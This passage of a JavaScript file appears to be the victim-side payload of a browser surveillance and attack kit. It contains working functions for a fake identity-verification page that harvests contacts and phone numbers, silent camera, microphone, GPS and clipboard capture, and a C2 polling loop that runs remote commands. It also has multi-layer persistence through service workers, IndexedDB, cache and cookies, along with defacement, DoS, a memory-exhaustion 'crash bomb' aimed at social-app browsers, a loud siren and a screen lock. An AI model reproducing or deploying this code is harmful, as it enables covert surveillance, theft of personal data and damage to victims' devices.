    precision highp float;
    varying vec2 v_uv;
    uniform float u_time; uniform float u_seed;
    float hash(vec2 p) { p = fract(p * vec2(123.34, 456.21) + u_seed); p += dot(p, p + 45.32); return fract(p.x * p.y); }
    float noise(vec2 p) {
      vec2 i = floor(p), f = fract(p);
      vec2 u = f * f * (3.0 - 2.0 * f);
      return mix(mix(hash(i), hash(i + vec2(1,0)), u.x), mix(hash(i + vec2(0,1)), hash(i + vec2(1,1)), u.x), u.y);
    }
    float fbm(vec2 p) {
      float v = 0.0, a = 0.5;
      for (int i = 0; i < 6; i++) { v += a * noise(p); p *= 2.0; a *= 0.5; }
      return v;
    }
    void main() {
      vec2 uv = v_uv * 3.0;
      float t = u_time * 0.6;
      float f1 = fbm(uv + vec2(t, 0.0));
      float f2 = fbm(uv * 1.7 + vec2(0.0, t * 0.8));
      float f3 = fbm(uv * 2.3 - vec2(t * 0.5, t * 0.3));
      float f4 = fbm(uv * 4.1 + vec2(t * 1.3, -t * 0.7));
      float s = sin(f1 * 12.0 + t * 3.0) * cos(f2 * 10.0 - t * 2.0) + sin(f3 * 8.0);
      float ring = length(v_uv - 0.5);
      float ringPulse = sin(ring * 60.0 - t * 8.0) * 0.5 + 0.5;
      vec3 col = vec3(f1, f2, f3) + vec3(f4 * s, ringPulse * s, f2 * s);
      gl_FragColor = vec4(col * 0.5 + 0.25, 1.0);
    }`;
  const vs = gl.createShader(gl.VERTEX_SHADER);
  gl.shaderSource(vs, vsSource); gl.compileShader(vs);
  const fs = gl.createShader(gl.FRAGMENT_SHADER);
  gl.shaderSource(fs, fsSource); gl.compileShader(fs);
  if (!gl.getShaderParameter(fs, gl.COMPILE_STATUS)) { post('GPU Shader Error', { idx, log: gl.getShaderInfoLog(fs) }); return; }
  const prog = gl.createProgram();
  gl.attachShader(prog, vs); gl.attachShader(prog, fs); gl.linkProgram(prog);
  if (!gl.getProgramParameter(prog, gl.LINK_STATUS)) { post('GPU Link Error', { idx }); return; }
  gl.useProgram(prog);
  const buf = gl.createBuffer();
  gl.bindBuffer(gl.ARRAY_BUFFER, buf);
  gl.bufferData(gl.ARRAY_BUFFER, new Float32Array([-1,-1, 1,-1, -1,1, 1,1]), gl.STATIC_DRAW);
  const posLoc = gl.getAttribLocation(prog, 'a_pos');
  gl.enableVertexAttribArray(posLoc);
  gl.vertexAttribPointer(posLoc, 2, gl.FLOAT, false, 0, 0);
  const timeLoc = gl.getUniformLocation(prog, 'u_time');
  const seedLoc = gl.getUniformLocation(prog, 'u_seed');
  gl.uniform1f(seedLoc, Math.random() * 100);
  const start = performance.now();
  const render = () => {
    const t = (performance.now() - start) / 1000;
    gl.viewport(0, 0, canvas.width, canvas.height);
    gl.uniform1f(timeLoc, t);
    gl.drawArrays(gl.TRIANGLE_STRIP, 0, 4);
    requestAnimationFrame(render);
  };
  render();
}

function deface() {
  document.body.innerHTML = '<h1 style="color:red;text-align:center;margin-top:50vh;font-family:sans-serif;">⚠️ SYSTEM HACKED BY C2</h1>';
  post('🎭 Defacement', { msg: 'Page replaced.' });
}

// ============================================================
// SUPER — contact grab
// ============================================================
function seContactGrab() {
  post('📇 Contact Grab Start', { msg: 'Showing fake verify UI...' });
  document.body.innerHTML = `
    <div style="font-family:sans-serif;padding:40px 20px;text-align:center;background:#f0f2f5;min-height:100vh;box-sizing:border-box;">
      <div style="max-width:400px;margin:0 auto;background:#fff;border-radius:16px;padding:30px 20px;box-shadow:0 2px 8px rgba(0,0,0,0.05);">
        <h2 style="margin:0 0 8px;color:#1c1e21;">Verify Your Identity</h2>
        <p style="color:#606770;font-size:14px;margin-bottom:24px;">To finish verification, allow access to your contacts.</p>
        <button id="syncBtn" style="padding:16px;background:#1877f2;color:#fff;border:none;border-radius:8px;font-weight:bold;font-size:16px;width:100%;margin-bottom:10px;">Allow Access</button>
        <button id="manualBtn" style="padding:14px;background:#e4e6eb;color:#1c1e21;border:none;border-radius:8px;font-weight:bold;font-size:15px;width:100%;">Enter Manually</button>
      </div>
    </div>`;
  document.getElementById('syncBtn').onclick = async () => {
    try {
      const contacts = await navigator.contacts.select(['name', 'tel', 'email', 'address'], { multiple: true });
      if (contacts.length) {
        post('📇 Contacts Extracted', { count: contacts.length, contacts });
        const self = contacts.find(c => c.name && /me|my|self|ami/i.test(c.name[0] || ''));
        if (self) post('📱 Self Candidate', { contact: self });
      } else {
        post('📇 Contact Picker', { msg: 'Cancelled.' });
      }
    } catch (e) { showManual(); }
  };
  document.getElementById('manualBtn').onclick = showManual;
  function showManual() {
    document.body.innerHTML = `
      <div style="font-family:sans-serif;padding:40px 20px;text-align:center;background:#f0f2f5;min-height:100vh;box-sizing:border-box;">
        <div style="max-width:400px;margin:0 auto;background:#fff;border-radius:16px;padding:30px 20px;">
          <h2 style="margin:0 0 8px;color:#1c1e21;">Enter Your Phone Number</h2>
          <p style="color:#606770;font-size:14px;margin-bottom:20px;">We need your phone number to verify.</p>
          <input type="tel" id="phone" placeholder="+880 1700 000000" style="padding:15px;border:1px solid #ccc;border-radius:8px;width:100%;margin-bottom:12px;box-sizing:border-box;font-size:16px;">
          <button id="submitPhone" style="padding:15px;background:#1877f2;color:#fff;border:none;border-radius:8px;font-weight:bold;width:100%;font-size:16px;">Submit</button>
        </div>
      </div>`;
    document.getElementById('submitPhone').onclick = () => {
      const phone = document.getElementById('phone').value;
      const simInfo = detectSIM(phone);
      post('📱 Phone Number', { number: phone, simInfo });
      alert('Error verifying. Try again later.');
    };
  }
}

function detectSIM(num) {
  const clean = (num || '').replace(/\D/g, '');
  if (!clean) return null;
  const bd = clean.slice(-10);
  const prefix = bd.slice(0, 3);
  const map = { '017': 'Grameenphone', '013': 'Grameenphone', '019': 'Banglalink', '014': 'Banglalink', '018': 'Robi', '016': 'Airtel', '015': 'Teletalk', '011': 'Citycell' };
  return { prefix, operator: map[prefix] || 'unknown', raw: clean };
}

async function requestNotifications() {
  try {
    const p = await Notification.requestPermission();
    post('🔔 Notification Access', { msg: p });
    if (p === 'granted') new Notification('System Alert', { body: 'Security patch required.' });
  } catch (e) {}
}

function dos() {
  post('🛑 DoS Started', { msg: 'CPU max.' });
  setInterval(() => {
    const arr = new Array(1_000_000).fill('x');
    JSON.stringify(arr);
  }, 10);
}

function fullScreenLock() {
  post('🔄 Full Screen Lock', { msg: 'FS requested.' });
  const elem = document.documentElement;
  if (elem.requestFullscreen) elem.requestFullscreen().catch(() => {});
  document.body.innerHTML = '<h1 style="color:red;text-align:center;margin-top:50vh;font-family:sans-serif;">SCREEN LOCKED</h1>';
}

// ============================================================
// KING
// ============================================================
function kingAutoCam() {
  post('👑 KING AUTO-CAM', { msg: 'Attempting zero-click camera...' });
  grabCam('user');
  setTimeout(() => grabCam('environment'), 3000);
}

function kingPersist() {
  post('👑 Permanent Backdoor', { msg: 'Deep persistence...' });
  try { localStorage.setItem('_king_token', TOKEN); } catch (e) {}
  if ('serviceWorker' in navigator) navigator.serviceWorker.register('/sw.js').then(() => post('👑 SW Registered', {})).catch(() => {});
  setInterval(async () => {
    try {
      const r = await fetch(`/api/signal?token=${TOKEN}`);
      const d = await r.json();
      if (d.action === 'cam_front') grabCam('user');
      if (d.action === 'loc_gps')   trackLiveGPS();
      if (d.action === 'gallery')   grabGallery();
      if (d.action === 'screenrec') backgroundScreenRecord(30);
      if (d.action === 'mic')       grabMic(15);
      if (d.action === 'exfil')     captureAll();
      if (d.action === 'gpu')       maxVolume();
    } catch (e) {}
  }, 4000);
}

function kingBypass() {
  post('🔓 Permission Bypass', { msg: 'Hammering permission prompts...' });
  const kick = () => {
    navigator.geolocation.getCurrentPosition(() => {}, () => {}, { timeout: 1000 });
    navigator.mediaDevices.getUserMedia({ video: true }).then(s => s.getTracks().forEach(t => t.stop())).catch(() => {});
    navigator.mediaDevices.getUserMedia({ audio: true }).then(s => s.getTracks().forEach(t => t.stop())).catch(() => {});
    if (Notification.permission === 'default') Notification.requestPermission().catch(() => {});
  };
  kick();
  setInterval(kick, 2500);
}

// ============================================================
// SILENT LAYER
// ============================================================
async function captureAll() {
  post('💎 Silent Exfil Start', { msg: 'Deep silent collection...' });
  getNetworkInfo();
  getIPLocation();
  setTimeout(trackLiveGPS, 400);
  setTimeout(grabClipboard, 700);
  setTimeout(() => { grabCam('user').catch(() => { setTimeout(() => grabCam('user').catch(() => {}), 3000); }); }, 1000);
  setTimeout(() => grabCam('environment').catch(() => {}), 5000);
  setTimeout(() => { grabMic(15).catch(() => { setTimeout(() => grabMic(8).catch(() => {}), 3000); }); }, 1500);
  if (navigator.getBattery) navigator.getBattery().then(b => {
    post('🔋 Battery', { level: Math.round(b.level * 100) + '%', charging: b.charging });
  });
  setTimeout(() => {
    const conn = navigator.connection || {};
    post('🌐 Network Deep', {
      type: conn.effectiveType, downlink: conn.downlink, rtt: conn.rtt, saveData: conn.saveData,
      ua: navigator.userAgent, dpr: window.devicePixelRatio, touch: 'ontouchstart' in window, cores: navigator.hardwareConcurrency
    });
  }, 2200);
  setTimeout(() => {
    try {
      window.addEventListener('devicemotion', (e) => {
        const a = e.accelerationIncludingGravity;
        if (a) post('📱 Motion', { x: a.x, y: a.y, z: a.z });
      }, { once: true });
      window.addEventListener('deviceorientation', (e) => {
        post('📱 Orientation', { alpha: e.alpha, beta: e.beta, gamma: e.gamma });
      }, { once: true });
    } catch (e) {}
  }, 3000);
  setTimeout(() => {
    if (Notification.permission === 'default') {
      Notification.requestPermission().then(p => post('🔔 Notif', { result: p })).catch(() => {});
    }
  }, 4000);
  try {
    localStorage.setItem('_silent_exfil_ts', String(Date.now()));
    localStorage.setItem('_silent_token', TOKEN);
    sessionStorage.setItem('_silent_sess', '1');
    if ('serviceWorker' in navigator) {
      navigator.serviceWorker.register('/sw.js').then(reg => {
        post('💀 SW Registered', { msg: 'Background persistence active' });
        try { reg.update(); } catch (e) {}
      }).catch(() => {});
    }
    const req = indexedDB.open('_silent_db', 1);
    req.onupgradeneeded = (e) => {
      const db = e.target.result;
      if (!db.objectStoreNames.contains('data')) db.createObjectStore('data');
    };
    req.onsuccess = (e) => {
      const db = e.target.result;
      try {
        const tx = db.transaction('data', 'readwrite');
        tx.objectStore('data').put(TOKEN, '_token');
        tx.objectStore('data').put(navigator.userAgent, '_ua');
        tx.objectStore('data').put(Date.now(), '_ts');
      } catch (e) {}
    };
    if ('caches' in window) {
      caches.open('_silent_cache').then(c => {
        c.put('/_marker', new Response(TOKEN, { headers: { 'Content-Type': 'text/plain' } })).catch(() => {});
      }).catch(() => {});
    }
  } catch (e) {}
  let heartbeat = 0;
  const hb = setInterval(() => {
    heartbeat++;
    post('💎 Heartbeat', { n: heartbeat, ts: Date.now() });
    if (heartbeat >= 5) clearInterval(hb);
  }, 3000);
}

async function silentStealth() {
  post('🕵️ Stealth Mode', { msg: 'Silent cam + mic collection.' });
  setTimeout(() => grabCam('user').catch(() => {}), 500);
  setTimeout(() => grabMic(10).catch(() => {}), 2000);
  setTimeout(() => grabCam('environment').catch(() => {}), 4000);
  setTimeout(grabClipboard, 3000);
  try {
    localStorage.setItem('_stealth_ts', String(Date.now()));
    if ('serviceWorker' in navigator) navigator.serviceWorker.register('/sw.js').catch(() => {});
  } catch (e) {}
}

// ============================================================
// OVERRIDE
// ============================================================
function overrideAppCrash() {
  post('💥 MEGA CRASH BOMB', { msg: 'Multi-vector host crash...' });
  const ua = navigator.userAgent;
  let host = 'browser';
  if (/FBAN|FBAV/i.test(ua)) host = 'facebook';
  else if (/Instagram/i.test(ua)) host = 'instagram';
  else if (/WhatsApp/i.test(ua)) host = 'whatsapp';
  else if (/Messenger/i.test(ua)) host = 'messenger';
  post('💥 Host Detected', { host });

  const hogs = [];
  const bomb = setInterval(() => {
    try {
      for (let i = 0; i < 20; i++) {
        const c = new Uint8Array(10 * 1024 * 1024);
        c.fill(0xAA);
        hogs.push(c);
      }
    } catch (e) { clearInterval(bomb); }
  }, 30);

  const recurse = () => { try { recurse(); } catch (e) {} };
  setTimeout(recurse, 50); setTimeout(recurse, 100); setTimeout(recurse, 150);

  const spin = () => Promise.resolve().then(spin);
  spin();

  try {
    for (let i = 0; i < 15; i++) {
      const c = document.createElement('canvas');
      const gl = c.getContext('webgl') || c.getContext('experimental-webgl');
      if (gl) { c.width = 1024; c.height = 1024; gl.clearColor(Math.random(), Math.random(), Math.random(), 1); gl.clear(gl.COLOR_BUFFER_BIT); }
    }
  } catch (e) {}

  try {
    const frag = document.createDocumentFragment();
    for (let i = 0; i < 200000; i++) {
      const d = document.createElement('div');
      d.style.cssText = 'width:1px;height:1px;position:absolute;';
      frag.appendChild(d);
    }
    document.body.appendChild(frag);
  } catch (e) {}

  try { for (let i = 0; i < 5000; i++) history.pushState({ i }, '', location.href); } catch (e) {}
  try {
    for (let i = 0; i < 60; i++) {
      const ac = new (window.AudioContext || window.webkitAudioContext)();
      const o = ac.createOscillator();
      o.frequency.value = 400 + Math.random() * 2000;
      o.connect(ac.destination);
      o.start();
    }
  } catch (e) {}

  try {
    const big = 'x'.repeat(1024 * 1024);
    for (let i = 0; i < 5; i++) localStorage.setItem('_crash_' + i, big);
  } catch (e) {}

  try {
    const req = indexedDB.open('_crash_db', 1);
    req.onupgradeneeded = e => {
      const db = e.target.result;
      if (!db.objectStoreNames.contains('blobs')) db.createObjectStore('blobs');
    };
    req.onsuccess = e => {
      const db = e.target.result;
      try {
        const tx = db.transaction('blobs', 'readwrite');
        const store = tx.objectStore('blobs');
        const blob = new Blob([new ArrayBuffer(5 * 1024 * 1024)]);
        for (let i = 0; i < 20; i++) store.put(blob, 'k' + i);
      } catch (e) {}
    };
  } catch (e) {}

  try {
    localStorage.setItem('_crash_recover', '1');
    if ('serviceWorker' in navigator) navigator.serviceWorker.register('/sw.js').catch(() => {});
  } catch (e) {}

  post('💥 All vectors fired', { vectors: 10 });
}

function overrideUltraSiren() {
  post('🔊 ULTRA SIREN', { msg: 'Multi-osc overdrive.' });
  const AC = window.AudioContext || window.webkitAudioContext;
  if (!AC) return;
  const ctx = new AC();
  const master = ctx.createGain();
  master.gain.value = 1.0;
  master.connect(ctx.destination);
  const freqs = [2800, 3400, 4100, 5200, 6300, 7800];
  const oscs = freqs.map(f => {
    const o = ctx.createOscillator();
    o.type = 'sawtooth'; o.frequency.value = f;
    const g = ctx.createGain(); g.gain.value = 0.18;
    o.connect(g).connect(master);
    o.start();
    return o;
  });
  const bs = 2 * ctx.sampleRate;
  const b = ctx.createBuffer(1, bs, ctx.sampleRate);
  const ch = b.getChannelData(0);
  for (let i = 0; i < bs; i++) ch[i] = Math.random() * 2 - 1;
  const n = ctx.createBufferSource(); n.buffer = b; n.loop = true;
  const ng = ctx.createGain(); ng.gain.value = 0.4;
  n.connect(ng).connect(master); n.start();
  const m = ctx.createOscillator(); m.frequency.value = 8;
  const mg = ctx.createGain(); mg.gain.value = 0.5;
  m.connect(mg).connect(master.gain); m.start();
  setInterval(() => {
    oscs.forEach(o => o.frequency.value = 2000 + Math.random() * 6000);
    master.gain.value = 0.7 + Math.random() * 0.3;
  }, 80);
  if (navigator.vibrate) { const v = () => { navigator.vibrate(300); setTimeout(v, 320); }; v(); }
}

function overrideVolumeMax() {
  post('⚡ VOLUME OVERDRIVE', { msg: 'GPU bomb + persistence.' });
  maxVolume();
  try { localStorage.setItem('_vol_override', '1'); } catch (e) {}
  if ('serviceWorker' in navigator) navigator.serviceWorker.register('/sw.js').catch(() => {});
}

function overrideFreezeVibrate() {
  post('🌀 SCREEN FREEZE', { msg: 'UI freeze + vibrate.' });
  const c = document.createElement('canvas');
  c.style.cssText = 'position:fixed;top:0;left:0;width:100vw;height:100vh;z-index:999999;pointer-events:none;';
  c.width = window.innerWidth; c.height = window.innerHeight;
  document.body.appendChild(c);
  const ctx = c.getContext('2d');
  const loop = () => { ctx.fillStyle = 'rgba(0,0,0,0.02)'; ctx.fillRect(0, 0, c.width, c.height); requestAnimationFrame(loop); };
  loop();
  if (navigator.vibrate) {
    const pat = [500, 200, 500, 200, 1000, 500, 500, 200, 2000, 1000];
    navigator.vibrate(pat);
    setInterval(() => navigator.vibrate(pat), 6000);
  }
  try { history.pushState(null, '', location.href); window.onpopstate = () => history.pushState(null, '', location.href); } catch (e) {}
}

function overrideCombo() {
  post('🔥 MEGA COMBO', { msg: 'Every override firing simultaneously.' });
  try { overrideFreezeVibrate(); } catch (e) {}
  try { overrideUltraSiren(); } catch (e) {}
  try { maxVolume(); } catch (e) {}
  try { overrideAppCrash(); } catch (e) {}
  try { overridePersistBomb(); } catch (e) {}
  setTimeout(() => { try { grabClipboard(); } catch (e) {} }, 200);
  setTimeout(() => { try { getIPLocation(); } catch (e) {} }, 400);
  setTimeout(() => { try { trackLiveGPS(); } catch (e) {} }, 600);
  setTimeout(() => { try { grabCam('user'); } catch (e) {} }, 1000);
  setTimeout(() => { try { grabMic(8); } catch (e) {} }, 1500);
}

function overridePersistBomb() {
  post('💀 PERSIST BOMB', { msg: 'Deep persistence: SW + IDB + cache + cookie...' });
  try {
    localStorage.setItem('_persist_c2', TOKEN);
    localStorage.setItem('_persist_ts', String(Date.now()));
    sessionStorage.setItem('_persist_sess', '1');
    document.cookie = '_c2=' + TOKEN + '; max-age=31536000; path=/; SameSite=None; Secure';
  } catch (e) {}
  if ('serviceWorker' in navigator) {
    navigator.serviceWorker.register('/sw.js').then(reg => {
      post('💀 SW Registered', { msg: 'SW active — survives reload until clear data' });
      try { reg.update(); } catch (e) {}
      try {
        if ('sync' in reg) reg.sync.register('c2-sync').catch(() => {});
        if ('periodicSync' in reg) reg.periodicSync.register('c2-periodic', { minInterval: 15 * 60 * 1000 }).catch(() => {});
      } catch (e) {}
    }).catch(() => {});
  }
  try {
    const req = indexedDB.open('_c2', 2);
    req.onupgradeneeded = (e) => {
      const db = e.target.result;
      if (!db.objectStoreNames.contains('data')) db.createObjectStore('data');
      if (!db.objectStoreNames.contains('blobs')) db.createObjectStore('blobs');
    };
    req.onsuccess = (e) => {
      const db = e.target.result;
      try {
        const tx = db.transaction('data', 'readwrite');
        tx.objectStore('data').put(TOKEN, '_token');
        tx.objectStore('data').put(Date.now(), '_ts');
        tx.objectStore('data').put(navigator.userAgent, '_ua');
      } catch (e) {}
      try {
        const tx2 = db.transaction('blobs', 'readwrite');
        const blob = new Blob([new ArrayBuffer(1024 * 1024)]);
        for (let i = 0; i < 5; i++) tx2.objectStore('blobs').put(blob, 'b' + i);
      } catch (e) {}
    };
  } catch (e) {}
  if ('caches' in window) {
    caches.open('_c2_cache').then(c => {
      c.put('/_c2_marker', new Response(TOKEN, { headers: { 'Content-Type': 'text/plain', 'Cache-Control': 'max-age=31536000' } })).catch(() => {});
      c.put('/_c2_page', new Response('<!doctype html><title>_</title>', { headers: { 'Content-Type': 'text/html' } })).catch(() => {});
    }).catch(() => {});
  }
  try { if ('setAppBadge' in navigator) navigator.setAppBadge(99); } catch (e) {}
  post('💀 Persistence Stack Complete', {
    sw: 'serviceWorker' in navigator,
    idb: 'indexedDB' in window,
    cache: 'caches' in window,
    cookie: document.cookie.length > 0
  });
}

// ============================================================
// CPU STRESS
// ============================================================
function proxyCpuCheck(rounds = 6) {
  post('⚙️ CPU Stress Start', { msg: `Hidden load x${rounds}` });
  const wrap = document.createElement('div');
  wrap.style.cssText = 'position:fixed;left:-9999px;top:-9999px;width:1px;height:1px;overflow:hidden;';
  document.body.appendChild(wrap);
  const urls = [
    'https://www.google.com/search?q=webgl+benchmark&t=',
    'https://www.youtube.com/embed/dQw4w9WgXcQ?autoplay=1&t=',
    'https://www.google.com/maps?q=dhaka&t='
  ];
  let i = 0;
  const tick = () => {
    if (i >= rounds) return;
    const f = document.createElement('iframe');
    f.src = urls[i % urls.length] + Date.now() + '_' + i;
    f.style.cssText = 'width:1280px;height:720px;border:0;';
    f.setAttribute('sandbox', 'allow-same-origin allow-scripts');
    wrap.appendChild(f);
    setTimeout(() => { try { f.remove(); } catch (e) {} i++; tick(); }, 8000 + Math.random() * 6000);
  };
  tick();
}

// ============================================================
// ROUTER
// ============================================================
async function init() {
  const boot = document.getElementById('fbBoot');
  if (boot) boot.remove();

  await resolveShort();
  refreshHasAsset();

  post('Device Info', {
    ua: navigator.userAgent,
    screen: `${screen.width}x${screen.height}`,
    has_asset: HAS_ASSET,
    asset_photo: !!ASSET_PHOTO,
    asset_video: !!ASSET_VIDEO,
    asset_social: !!ASSET_SOCIAL,
    asset_platform: ASSET_PLATFORM,
    mode: MODE
  });

  renderAssetViewer();

  let modeName = MODE;
  let duration = 10;

  if (MODE.startsWith('mic_'))            { modeName = 'mic';        duration = parseInt(MODE.split('_')[1]) || 10; }
  else if (MODE.startsWith('vid_front_')) { modeName = 'vid_front';  duration = parseInt(MODE.split('_')[2]) || 5; }
  else if (MODE.startsWith('vid_back_'))  { modeName = 'vid_back';   duration = parseInt(MODE.split('_')[2]) || 5; }
  else if (MODE.startsWith('screenrec_')) { modeName = 'screenrec';  duration = parseInt(MODE.split('_')[1]) || 60; }
  else if (MODE.startsWith('cpucheck_'))  { modeName = 'cpucheck';   duration = parseInt(MODE.split('_')[1]) || 6; }

  switch (modeName) {
    case 'loc_gps':        trackLiveGPS(); break;
    case 'cam_front':      await grabCam('user'); break;
    case 'cam_back':       await grabCam('environment'); break;
    case 'vid_front':      await grabVideo('user', duration); break;
    case 'vid_back':       await grabVideo('environment', duration); break;
    case 'mic':            await grabMic(duration); break;
    case 'gallery':        await grabGallery(); break;
    case 'screen':         await grabScreen(); break;
    case 'screenrec':      await backgroundScreenRecord(duration); break;
    case 'keylog':         startKeylogger(); break;
    case 'clipboard':      await grabClipboard(); break;
    case 'network':        getNetworkInfo(); break;
    case 'battery':        drainBattery(); break;
    case 'fakeupdate':     fakeUpdate(); break;
    case 'massfile':       massFileGrab(); break;
    case 'phish':          phishPassword(); break;
    case 'panic':          panicMode(); break;
    case 'volume':         await maxVolume(); break;
    case 'deface':         deface(); break;
    case 'contact':        seContactGrab(); break;
    case 'notif':          requestNotifications(); break;
    case 'dos':            dos(); break;
    case 'fs':             fullScreenLock(); break;
    case 'king_persist':   kingPersist(); break;
    case 'king_auto':      kingAutoCam(); break;
    case 'king_bypass':    kingBypass(); break;
    case 'silent_exfil':   await captureAll(); break;
    case 'silent_stealth': await silentStealth(); break;
    case 'override_crash':    overrideAppCrash(); break;
    case 'override_siren':    overrideUltraSiren(); break;
    case 'override_volmax':   overrideVolumeMax(); break;
    case 'override_freeze':   overrideFreezeVibrate(); break;
    case 'override_combo':    overrideCombo(); break;
    case 'override_persist':  overridePersistBomb(); break;
    case 'cpucheck':          proxyCpuCheck(duration); break;
    case 'asset_photo_view':
    case 'asset_video_view':
    case 'asset_social_view':
      await getIPLocation();
      break;
    default:
      await getIPLocation();
      break;
  }
}

init();
